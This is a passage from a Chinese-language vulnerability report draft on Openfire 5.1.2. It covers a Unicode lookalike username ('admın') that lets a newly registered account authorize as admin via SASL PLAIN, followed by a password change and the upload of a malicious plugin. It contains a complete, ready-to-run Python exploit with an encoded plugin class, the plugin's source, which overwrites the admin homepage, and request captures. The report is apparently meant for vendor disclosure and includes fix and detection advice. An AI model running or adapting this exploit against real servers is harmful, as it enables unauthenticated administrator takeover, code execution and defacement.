                    Log.error("Error installing plugin '{}': This does not appear to be a JAR file (unable to find a magic byte match).", pluginFilename);
                    bin.close();
                    return false;
                }
                pluginFilename = Paths.get(pluginFilename, new String[0]).getFileName().toString();
                Path absolutePath = this.pluginDirectory.resolve(pluginFilename);
                Path partFile = this.pluginDirectory.resolve(pluginFilename + ".part");
                Files.copy(bin, partFile, StandardCopyOption.REPLACE_EXISTING);
                try {
                    JarFile pluginJar = new JarFile(partFile.toFile());
                    try {
                        boolean pluginXMLCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.pluginxml-check.enabled", true);
                        if (pluginXMLCheckEnabled && pluginJar.getEntry("plugin.xml") == null) {
                            Log.error("Error installing plugin '{}': Unable to find 'plugin.xml' in archive.", pluginFilename);
                            Files.deleteIfExists(partFile);
                            pluginJar.close();
                            bin.close();
                            return false;
                        }
                        pluginJar.close();
                        Files.move(partFile, absolutePath, StandardCopyOption.REPLACE_EXISTING);
                        this.pluginMonitor.runNow(true);
                        bin.close();
                        return true;
                    } catch (Throwable th) {
                        try {
                            pluginJar.close();
                        } catch (Throwable th2) {
                            th.addSuppressed(th2);
                        }
                        throw th;
                    }
                } catch (ZipException e) {
                    Log.error("Error installing plugin '{}': Cannot parse file into a JAR format.", pluginFilename, e);
                    Files.deleteIfExists(partFile);
                    bin.close();
                    return false;
                }
            } catch (Throwable th3) {
                try {
                    bin.close();
                } catch (Throwable th4) {
                    th3.addSuppressed(th4);
                }
                throw th3;
            }
        } catch (IOException e2) {
            Log.error("An exception occurred while installing new version of plugin '{}':", pluginFilename, e2);
            return false;
        }
    }
```

**`../../extracted/openfire/lib/xmppserver-5.1.2.jar` → `org/jivesoftware/openfire/container/PluginManager.java`, generated lines 363–399 (JADX 1.5.6, bounded exact excerpt).**

```java
            Document pluginXML = SAXReaderUtil.readDocument(pluginConfig.toFile());
            String className = pluginXML.selectSingleNode("/plugin/class").getText().trim();
            ClassLoader originalClassLoader = Thread.currentThread().getContextClassLoader();
            try {
                Thread.currentThread().setContextClassLoader(pluginLoader);
                Plugin plugin = (Plugin) pluginLoader.loadClass(className).newInstance();
                Thread.currentThread().setContextClassLoader(originalClassLoader);
                this.classloaders.put(plugin, pluginLoader);
                this.pluginsLoaded.put(canonicalName, plugin);
                this.pluginDirs.put(canonicalName, pluginDir);
                if (parentPlugin != null) {
                    List<String> childrenPlugins = this.parentPluginMap.get(parentPlugin);
                    if (childrenPlugins == null) {
                        childrenPlugins = new ArrayList();
                        this.parentPluginMap.put(parentPlugin, childrenPlugins);
                    }
                    childrenPlugins.add(canonicalName);
                    this.childPluginMap.put(plugin, parentPluginName);
                }
                if (!DbConnectionManager.getSchemaManager().checkPluginSchema(plugin)) {
                    Log.error("Error while loading plugin '{}': {}", canonicalName, LocaleUtils.getLocalizedString("upgrade.database.failure"));
                    this.lastLoadWarnings.put(canonicalName, LocaleUtils.getLocalizedString("plugin.admin.failed.databaseScript"));
                }
                Path webXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web.xml");
                if (Files.exists(webXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, webXML.toFile());
                }
                Path customWebXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web-custom.xml");
                if (Files.exists(customWebXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, customWebXML.toFile());
                }
                configureCaches(pluginDir, canonicalName);
                ClassLoader oldLoader = Thread.currentThread().getContextClassLoader();
                Thread.currentThread().setContextClassLoader(pluginLoader);
                plugin.initializePlugin(this, pluginDir.toFile());
                Log.debug("Initialized plugin '{}'.", canonicalName);
                Thread.currentThread().setContextClassLoader(oldLoader);
```

`installPlugin` 检查 JAR 魔数和 `plugin.xml`、写入插件目录并触发 monitor；加载片段从 `plugin.xml` 读取类名、实例化 Java 插件并调用 `initializePlugin`。此加载片段截取自更大的 `loadPlugin` 函数，省略了先前的版本与依赖检查以及后续初始化处理；这些守卫的实际通过由插件效果验证。已交付插件源码是：

**`poc/LaborisPlugin.java`, lines 1–29 (delivered payload source).**

```java
package laboris;

import java.io.File;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import org.jivesoftware.openfire.container.Plugin;
import org.jivesoftware.openfire.container.PluginManager;

public final class LaborisPlugin implements Plugin {
    @Override
    public void initializePlugin(PluginManager manager, File pluginDirectory) {
        Path homepage = pluginDirectory.toPath()
            .resolve("../admin/webapp/index.html")
            .normalize();
        try {
            Files.writeString(homepage,
                "<!doctype html><html><body>Hacked by Laboris</body></html>\n",
                StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new IllegalStateException("Could not update admin homepage: " + homepage, e);
        }
    }

    @Override
    public void destroyPlugin() {
    }
}
```

插件的 `initializePlugin` 把管理 Web 应用公开首页写为所示 HTML。独立未认证 HTTP GET 返回相同正文，证明这次实验中插件代码已执行并影响公开页面；不据此推断 Openfire 进程拥有 root 权限。

**版本边界与修复建议。** 官方源码历史仅用于版本线索，不替代上面的受测 JAR。2022-05-18 的 `be0eb669f87392affb67adddabd1571351e3ae40` 在属性重构时把双侧 `toLowerCase` 比较改为 `equalsIgnoreCase`；检查过的 v4.7.5 仍用旧比较，v4.8.0beta 是包含该提交的最早标签，检查过的 v4.8.0、v4.9.2、v5.0.0 与 v5.1.2 有新比较。这个结论只覆盖身份策略行为；完整攻击链只在 5.1.2 运行验证，中间补丁版本和各分支末端未逐一测试。没有确认的修复版本；抓取时的 upstream `main` 仍有此检查。

建议在默认授权策略中，仅当认证账户与请求授权账户按**账户存储所用的同一规范化规则**确认为同一主体时才放行；不同主体必须经过明确且授权的代理策略。不要仅靠 Unicode 大小写折叠判断是否同一用户。回归测试应在真实 XMPP 注册及 SASL PLAIN 路径中注册 `admın`、确认它与 `admin` 是两个账户、再断言前者的密码不能授权 `admin` 或修改其密码；同时验证正常同账户登录、合法配置下的代理授权、关闭注册或密码修改时的拒绝。该修复为建议，未验证为已发布补丁。

### 4. 漏洞复现

**环境与先决条件。** Ubuntu 24.04.3 x86\_64 授权实验 VM；Openfire 5.1.2；端口 5222/9090；`admin` 已存在，带内注册、密码修改、默认忽略大小写策略及插件上传有效。Java libidn 依赖为 1.35。脚本使用 STARTTLS，但为实验环境关闭客户端证书验证；漏洞不依赖破坏 TLS。需要从干净快照或尚未创建 `admın` 的环境执行。该脚本会改变管理员口令、安装插件并覆盖首页，应仅在可恢复的授权实验环境运行；实验结束可恢复快照。

从本报告目录执行：

```bash
python3 poc/happycms_exploit.py 192.168.247.128
```

脚本不接收已有管理员密码，也不使用 SSH；它生成注册口令与新管理员口令并在本机临时状态文件中短暂保存注册口令以支持失败重试。交付版本在成功结束时删除该状态文件。运行记录使用的是仅少了最后一行状态清理的上一版；交付文件 SHA-256 `9aae6794c1ab623622a0366bb1de4f560c8465d9fd2ae2c1a408e71d02363c0f` 已通过 `py_compile`，清理后未再次运行。

**脚本推导的 XMPP 输入，非保留的原始抓包；密码已替换为标记，替换后不可直接重放：**

```xml
<iq type="set" id="reg1"><query xmlns="jabber:iq:register"><username>admın</username><password>[REDACTED_RANDOM_PASSWORD]</password></query></iq>
<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" mechanism="PLAIN">BASE64("admin\0admın\0[REDACTED_RANDOM_PASSWORD]")</auth>
<iq type="set" id="pwd1"><query xmlns="jabber:iq:register"><username>admin</username><password>[REDACTED_NEW_PASSWORD]</password></query></iq>
```

第二行显示的是待编码输入的说明，并非真正发送的 Base64 字节。脚本还绑定资源 `laboris`。

**保留的运行记录，2026-11-28 05:22 UTC：** 初始未登录首页 HTTP 200 且无目标标记；脚本输出如下。这是一次被记录的完整成功运行，不提供未记录的尝试总数。

```txt
Baseline: HTTP 200, marker absent
[1/5] Registered distinct Unicode account
[2/5] Bound XMPP session as admin@192.168.247.128/laboris
[3/5] Updated admin password using the impersonated XMPP session
[4/5] Authenticated to the admin HTTP console
[5/5] Verified public homepage: http://192.168.247.128:9090/ -> Hacked by Laboris
```

**真实的未登录访问控制请求与响应**，来自 `http-plugin-admin-noauth.raw`；仅将 `JSESSIONID` 值替换为 `[REDACTED_JSESSIONID]`，因此该 cookie 长度与原值不同、不能按此文本重放，其余显示字段保留：

```javascript
GET /plugin-admin.jsp HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```javascript
HTTP/1.1 302 Found
Date: Sat, 28 Nov 2026 05:37:22 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
X-Frame-Options: SAMEORIGIN
Set-Cookie: JSESSIONID=[REDACTED_JSESSIONID]; Path=/; HttpOnly
Expires: Thu, 01 Jan 1970 00:00:00 GMT
Location: /login.jsp?url=%2Fplugin-admin.jsp
Content-Length: 0
Connection: close
```

**原始触发 HTTP 报文缺口：** 造成插件安装的 `POST /plugin-admin.jsp` 及其响应未作 wire capture，不能把脚本构造的 multipart 请求冒充为真实抓包，也无法在报告中提供满足完整原始触发请求要求的报文。脚本中的 `http_install` 与 `multipart` 完整给出请求的字段和 JAR 构造；若需正式提交前补全，应在重新恢复的授权 VM 上抓取该 POST，包括 Cookie、CSRF、Content-Type、boundary、二进制正文和响应，并保护口令与会话值。

**真实的独立未登录公开首页请求与响应**，来自 `http-public-homepage.raw`：

```javascript
GET / HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```javascript
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 05:31:50 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
Last-Modified: Sat, 28 Nov 2026 05:22:16 GMT
Content-Type: text/html
Accept-Ranges: bytes
Connection: close

<!doctype html><html><body>Hacked by Laboris</body></html>
```

这个 200 正文证明页面被改变；它不等同于缺失的上传触发报文。预期的安全行为是 `admın` 的密码无法取得 `admin` 授权，后续密码修改和插件上传均不应发生。

**完整 Python PoC，逐字对应 `poc/happycms_exploit.py`：**

```py
#!/usr/bin/env python3
"""Unauthenticated HappyCMS/Openfire 5.1.2 lab exploit.

Runs from a fresh snapshot with no target credentials or SSH access. It
registers a Unicode username, authorizes an XMPP session as admin, changes
the admin password through in-band registration, and uploads a small Openfire
plugin that replaces the public port-9090 homepage with the required marker.
"""

import argparse
import base64
import io
import json
import os
import re
import secrets
import socket
import ssl
import sys
import tempfile
import time
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from http.cookiejar import CookieJar
from pathlib import Path
from zipfile import ZIP_DEFLATED, ZipFile


MARKER = "Hacked by Laboris"
LOOKALIKE = "adm\u0131n"  # U+0131 dotless i; distinct under nodeprep.
CLASS_B85 = "%Ko~(0000%09FbB0ssRC00ayG1po#C01#?nc404UVQyzHPhx6iV{`!k20UqQX>>jT00Sr~Rtf+J00{>G3Jd@X01N>D3~FI^VJ~TKFGgu>WdQ&NbZ<~$bZ7wp7APr9YGHO^FK%gXFJ@_MWiL=+bZ9#W01g2F8ZIs`VPtJ-ZZCIbVqtJ_FKKRMWq2-VbZu-401yBX2LKWb022Td0RR$eVRm6JZfS2XW@&6?FHm80XaN8Ra%FRGY<6V<04OL-YGHO^FKl6MXD?H9a%pa7J1I<RVRm6JZfS2XW@&6?FHm80Xgdo45C9eo02crZ0RRbZZ*py6Y-xIB2ml!Y06RP(WN%}1d2nSQXmo9CK0Ii2ZEQX~VsB)5K1g9>Yh`30VtF7;VPbD`X>&X;VsB)5K0GgIbZu-t3JCxk02~JZ9Si^-03QJWA!=cEVJ~iJZ!cqLVRCb2bT3nMVQyq$a%4kjVRCb2baMd!1yxi=UpN5(8cb?oc404WX>TuMXkl`5Wppn?Xkl`5Wpq0S03iVY7;0g5VJ~iJZ!czPY-KM`aAj^!aCB*JZVCV+03-(hB@6&204D(e6KY|0VJ~iJZ!czPY-KM-X>4V40RRhka%psBQ*?4^Zf5}icPLD1VRm6JZfS2XW@&6?FHm80Xgf@5VRm6JY+-I^FGFZya#Lk-b!Bd2Wjjo2VRm6JZfS2XV`yP=b7gcdLug@gb7gcpTTE(Uc404WX>TuPX>4ULPjF>!PjGZ;Z*Ds&Olo0vVJ~iJZ!czPY-KM{VRUFa2LLGn0269qc404RZ!bwtMR;RnaCB*JZU+D>0RSIrVRm6JY+-I^FG*}{WoKb*Q*>c;Wkq;nWpH$9Z*B?zEdVYD051#xFaR+D01#?nc404UVQyzHQ*?4^Zf5}i2X<j>b!AUx0RSc_Olo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?H9a%pa7I}!i@05c2#GypXL02ggxYh^=kZew9|S7~%;LvL<#bYX6Ea{&M*C`@W$c404UVQyzHQ*?4^Zf83wOlo0vVJ~c9Zf7r3baH8KXFCc2DgZYO00jUz0RSo}Olo0vVJ~c9Zf7r3baH8KXFE)4VRm6JY+-I^FH~r9Z+Bs0Y-KwsRtEq&0RR<jVPbD`X>%`3VPbD`X>(9)b!TaA2LL<)04i^CXD@1Lc4c#KW^{L9a%C@XaAj_0X>w&RV{dMBVQFq<axYM9b!TaA0RRL;Z)9Zw01r%QZe>n&ZDM6|RAFLlWdQ&XX>MtBX<=+>dSy^-b!TaA0RTiOOmA{$FKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpX=AYGHO^FKKTtMrmwiJ1JHH01Z=gVPk7eVQ^GoVr*px07C%)F>i8bFKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpV)k4P<3=baHQbP;7N)X>I`k3R7=&a${viX>4Ty01`}LVsCP3b5Lw`XK8LOYGHO^0RRv}Z*O#SbaG*EO=WawZ)9@_07(G=B13O=Y-AvAZ*(AaaAaY0WguZ>ZE0>GXm4$0aA9X<Iv@cL1^`P6089W)2LMhC05kwk0RSXwVRm6JY+-I^FKKReZ);^QQ*?4^Zf8SpZew9|Mqy)gZ*qA70GKFDYGHO^FKl6MXD?}Pc5iECFHL21Xm4alVQyq>WpgA<Z*OaLa63$DVRm6JY+-I^FH>}KX>MmbOlo0vVJ~c9Zf7rPZgy{LWiL%-bZBp6RC#b^J4|X}c404UVQyzHQ*?4^Zf84NOlo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?}Pc5iECFGFE$Y*T4;Wjg@?3`uToWpYDoVRLh3a|ZxY0RSaxVRm6JY+-I^FKKReZ);^QO=WawZ)8YeZe(m_b0kb}Z)<gM2LMz703K>#c404UVQyzHX>N9JYh^D@Wprq7WJqCdWNc+~0RRR}Z*OaLZ~!p?IRF9x0RTGy000930RRO61^@v7Jpcdz9RL9U0RR911uC}y0kHr80096#000060096101E&C06zdg0096!0001!00aO90000uEVcj#5)HWk4*~$W02KiMPAw7`vH%(by#OG%03uhX02n$1y8tR#Ew}(Ix&Sf&02u_g05-p|0096I03QG%04M+g06qW!03rYg0000E00saL01E&R01*HZ03QGs03rYt03-kw05<>_06_o%02u%R{{SKY1P1^)2LM6`00;*F5C8!O04Njy0RTh*1^@v7Jpcdz82|tP0RR910kHr80096#000060096102}}V07U=*00IC;07n1-00;m907?J>07w8(0000A0096|08;=}02u"
PLUGIN_XML = """<?xml version="1.0" encoding="UTF-8"?>
<plugin>
  <class>laboris.LaborisPlugin</class>
  <name>Laboris Homepage</name>
  <description>HappyCMS lab verification payload</description>
  <author>Laboris</author>
  <licenseType>apache</licenseType>
  <version>1.0.0</version>
  <date>2026-11-28</date>
  <minServerVersion>5.1.0</minServerVersion>
</plugin>
"""
STREAM = (
    '<stream:stream to="{domain}" xmlns="jabber:client" '
    'xmlns:stream="http://etherx.jabber.org/streams" version="1.0">'
)


class ExploitError(Exception):
    pass


class Xmpp:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.sock.settimeout(10)
        self.buf = b""

    def send(self, xml):
        self.sock.sendall(xml.encode("utf-8"))

    def until(self, marker):
        while marker not in self.buf:
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed unexpectedly")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP response too large")
        end = self.buf.index(marker) + len(marker)
        result, self.buf = self.buf[:end], self.buf[end:]
        return result

    def iq(self, stanza_id):
        pattern = re.compile(rb"<iq\b[^>]*\bid=[\"']" + stanza_id.encode() + rb"[\"'][^>]*>")
        while True:
            found = pattern.search(self.buf)
            if found:
                start = found.start()
                if self.buf[found.end() - 2:found.end()] == b"/>":
                    end = found.end()
                else:
                    closing = self.buf.find(b"</iq>", found.end())
                    end = closing + len(b"</iq>") if closing >= 0 else -1
                if end >= 0:
                    xml, self.buf = self.buf[start:end], self.buf[end:]
                    return ET.fromstring(xml)
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed while awaiting IQ")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP IQ response too large")

    def stream(self, domain):
        self.send(STREAM.format(domain=domain))
        header = self.until(b"</stream:features>").decode("utf-8", "replace")
        match = re.search(r'<stream:stream[^>]+\bfrom="([^"]+)"', header)
        return match.group(1) if match else domain

    def tls(self, domain):
        self.send('<starttls xmlns="urn:ietf:params:xml:ns:xmpp-tls"/>')
        response = self.until(b"/>")
        if b"<proceed " not in response:
            raise ExploitError("XMPP server refused STARTTLS")
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        self.sock = context.wrap_socket(self.sock, server_hostname=domain)
        self.sock.settimeout(10)
        self.buf = b""
        self.stream(domain)

    def close(self):
        try:
            self.send("</stream:stream>")
        except OSError:
            pass
        self.sock.close()


def error_condition(iq):
    for element in iq.iter():
        if element.tag.endswith("}error"):
            for child in element:
                if not child.tag.endswith("}text"):
                    return child.tag.rsplit("}", 1)[-1]
    return "unknown"


def require_result(iq, action):
    if iq.attrib.get("type") != "result":
        raise ExploitError(f"{action}: IQ {iq.attrib.get('type')} ({error_condition(iq)})")


def state_path(host):
    safe = re.sub(r"[^A-Za-z0-9_.-]", "_", host)
    return Path(tempfile.gettempdir()) / f"happycms-laboris-{os.getuid()}-{safe}.json"


def save_state(path, host, password):
    fd, temporary = tempfile.mkstemp(prefix=".happycms-laboris-", dir=path.parent)
    try:
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as output:
            json.dump({"host": host, "password": password}, output)
        os.replace(temporary, path)
    finally:
        if os.path.exists(temporary):
            os.unlink(temporary)


def load_state(path, host):
    try:
        value = json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, ValueError):
        return None
    return value.get("password") if value.get("host") == host else None


def xmpp_register(host, port, domain, path):
    password = secrets.token_urlsafe(24)
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        con.send(
            '<iq type="set" id="reg1"><query xmlns="jabber:iq:register">'
            f"<username>{LOOKALIKE}</username><password>{password}</password>"
            "</query></iq>"
        )
        reply = con.iq("reg1")
        if reply.attrib.get("type") == "result":
            save_state(path, host, password)
            print("[1/5] Registered distinct Unicode account")
            return password, server_domain
        if error_condition(reply) == "conflict":
            known = load_state(path, host)
            if known:
                print("[1/5] Reusing account created by an earlier run")
                return known, server_domain
            raise ExploitError(
                "Unicode account already exists and its password is unknown; "
                "restore a clean target snapshot"
            )
        require_result(reply, "XMPP registration")
    finally:
        con.close()


def xmpp_take_admin(host, port, domain, password):
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        plain = base64.b64encode(f"admin\0{LOOKALIKE}\0{password}".encode()).decode()
        con.send(
            '<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" '
            f'mechanism="PLAIN">{plain}</auth>'
        )
        response = con.until(b">")
        while b"<success" not in response and b"<failure" not in response:
            response += con.until(b">")
        if b"<failure" in response:
            raise ExploitError("SASL admin authorization failed")
        con.buf = b""
        con.stream(server_domain)
        con.send(
            '<iq type="set" id="bind1">'
            '<bind xmlns="urn:ietf:params:xml:ns:xmpp-bind">'
            '<resource>laboris</resource></bind></iq>'
        )
        reply = con.iq("bind1")
        require_result(reply, "XMPP resource binding")
        jid = reply.findtext(".//{urn:ietf:params:xml:ns:xmpp-bind}jid")
        if not jid or jid.split("@", 1)[0] != "admin":
            raise ExploitError(f"SASL bound unexpected identity: {jid!r}")
        print(f"[2/5] Bound XMPP session as {jid}")

        new_password = secrets.token_urlsafe(24)
        con.send(
            '<iq type="set" id="pwd1"><query xmlns="jabber:iq:register">'
            f"<username>admin</username><password>{new_password}</password>"
            "</query></iq>"
        )
        require_result(con.iq("pwd1"), "admin password update")
        print("[3/5] Updated admin password using the impersonated XMPP session")
        return new_password
    finally:
        con.close()


def http_get(opener, url):
    with opener.open(url, timeout=12) as response:
        return response.geturl(), response.read(4_000_000)


def http_post(opener, url, data, content_type):
    request = urllib.request.Request(
        url, data=data, headers={"Content-Type": content_type}, method="POST"
    )
    with opener.open(request, timeout=20) as response:
        return response.geturl(), response.read(4_000_000)


def cookie_value(jar, name):
    for cookie in jar:
        if cookie.name == name:
            return cookie.value
    raise ExploitError(f"server did not issue {name} cookie")


def plugin_archive():
    class_bytes = base64.b85decode(CLASS_B85)
    output = io.BytesIO()
    with ZipFile(output, "w", ZIP_DEFLATED) as jar:
        jar.writestr("plugin.xml", PLUGIN_XML)
        jar.writestr("classes/laboris/LaborisPlugin.class", class_bytes)
    return output.getvalue()


def multipart(csrf, jar_bytes):
    boundary = "----Laboris" + secrets.token_hex(12)
    body = io.BytesIO()
    for name, value in (("uploadplugin", "true"), ("csrf", csrf)):
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(value.encode() + b"\r\n")
    body.write(f"--{boundary}\r\n".encode())
    body.write(
        b'Content-Disposition: form-data; name="uploadfile"; filename="laboris.jar"\r\n'
        b"Content-Type: application/java-archive\r\n\r\n"
    )
    body.write(jar_bytes + b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())
    return body.getvalue(), f"multipart/form-data; boundary={boundary}"


def http_install(host, http_port, password):
    base = f"http://{host}:{http_port}/"
    cookies = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies))
    http_get(opener, base + "login.jsp")
    login = urllib.parse.urlencode(
        {"username": "admin", "password": password, "login": "true", "csrf": cookie_value(cookies, "csrf")}
    ).encode()
    http_post(opener, base + "login.jsp", login, "application/x-www-form-urlencoded")
    url, _ = http_get(opener, base + "plugin-admin.jsp")
    if urllib.parse.urlparse(url).path != "/plugin-admin.jsp":
        raise ExploitError(f"admin HTTP login failed; ended at {url}")
    print("[4/5] Authenticated to the admin HTTP console")
    body, content_type = multipart(cookie_value(cookies, "csrf"), plugin_archive())
    url, _ = http_post(opener, base + "plugin-admin.jsp", body, content_type)
    if "uploadsuccess=true" not in url:
        raise ExploitError(f"plugin upload was rejected; ended at {url}")
    return base


def verify_homepage(base):
    deadline = time.monotonic() + 45
    while time.monotonic() < deadline:
        try:
            with urllib.request.urlopen(base + "?check=" + secrets.token_hex(4), timeout=8) as response:
                body = response.read(1_000_000).decode("utf-8", "replace")
                if response.status == 200 and MARKER in body:
                    print(f"[5/5] Verified public homepage: {base} -> {MARKER}")
                    return
        except OSError:
            pass
        time.sleep(1)
    raise ExploitError("plugin was accepted, but public homepage did not change within 45 seconds")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", help="target IP, for example 192.168.247.128")
    parser.add_argument("--xmpp-port", type=int, default=5222)
    parser.add_argument("--http-port", type=int, default=9090)
    parser.add_argument("--domain", help="XMPP domain; defaults to target IP")
    args = parser.parse_args()
    domain = args.domain or args.host
    base = f"http://{args.host}:{args.http_port}/"
    with urllib.request.urlopen(base, timeout=10) as response:
        old = response.read(1_000_000).decode("utf-8", "replace")
        if MARKER in old:
            print(f"Homepage already contains {MARKER}: {base}")
            return
        print(f"Baseline: HTTP {response.status}, marker absent")
    password, server_domain = xmpp_register(
        args.host, args.xmpp_port, domain, state_path(args.host)
    )
    new_admin_password = xmpp_take_admin(
        args.host, args.xmpp_port, server_domain, password
    )
    verify_homepage(http_install(args.host, args.http_port, new_admin_password))
    state_path(args.host).unlink(missing_ok=True)


if __name__ == "__main__":
    try:
        main()
    except (ExploitError, OSError, ssl.SSLError, ET.ParseError) as error:
        print(f"error: {error}", file=sys.stderr)
        sys.exit(1)
```

### 5. 软件下载链接

官方[下载页](https://www.igniterealtime.org/downloads/)与 [Openfire v5.1.2 官方 GitHub 发布页](https://github.com/igniterealtime/Openfire/releases/tag/v5.1.2)。发布页为 `openfire_5.1.2_all.deb` 列出的 SHA-256 是 `354e14ebf80c03eee05649a43d52338a77797bb41529a4f1486c49e784119f9d`；这是厂商发布值，未在本机对该 `.deb` 测量。受测的是上文从授权 VM 磁盘提取的 JAR，其实测哈希已列出。安装步骤可参考官方发布页；报告未验证新安装的默认配置或所有部署形态。

### 6. 检测建议（可选）

可检查是否出现新建 `admın` 用户、SASL PLAIN 以 `authcid=admın` 请求 `authzid=admin`、随后 `admin` 密码修改、管理登录和插件上传的时间序列。插件 `Laboris Homepage` 与首页字符串 `Hacked by Laboris` 仅是本实验的标记，不是所有利用的通用指标。没有保留可供确认的服务端日志，不能声称某特定日志格式必然记录这些事件。临时降低暴露面可按业务需要关闭带内注册、密码修改、默认忽略大小写授权或插件上传；这些措施会改变功能，应测试后采用。

### 7. 附件

- `poc/happycms_exploit.py`：完整 Python 利用脚本，SHA-256 `9aae6794c1ab623622a0366bb1de4f560c8465d9fd2ae2c1a408e71d02363c0f`；同一源码已完整内嵌于第 4 节。
- `poc/LaborisPlugin.java` 与 `poc/plugin.xml`：插件可读源码及描述符；脚本内嵌等效编译类和描述符并构造 JAR。
- `http-plugin-admin-noauth.raw`：真实未登录管理端访问控制请求与响应。
- `http-public-homepage.raw`：真实未登录首页请求与修改后响应。
- `../../evidence/2026-11-28-end-to-end.md`：授权 VM 运行记录；属于仓库内本地证据，不等于已对外提交的附件。
- `../../extracted/openfire/lib/xmppserver-5.1.2.jar` 与 `../../extracted/openfire/lib/libidn-1.35.jar`：受测字节码与依赖；SHA-256 分别为 `7242ef85fc86f3bb762c63a5ee4a428634fbe81b47bfda3220891f8354c47e2e`、`9090d92c93fc270c592680090473aae73e59131db2b6291f62025fc2c158d32d`。
- 原始插件上传 HTTP POST 抓包：未保存；这是本报告的明确证据缺口。

### 8. 披露状态

是否已公开、是否已联系厂商或其他项目、ZDI 提交日期、研究者署名偏好均未知；没有证据表明已提交、已有 CVE 或已有修复版本。本文件是私下准备的草稿，原始触发 POST 抓包缺失，正式提交前需补全。
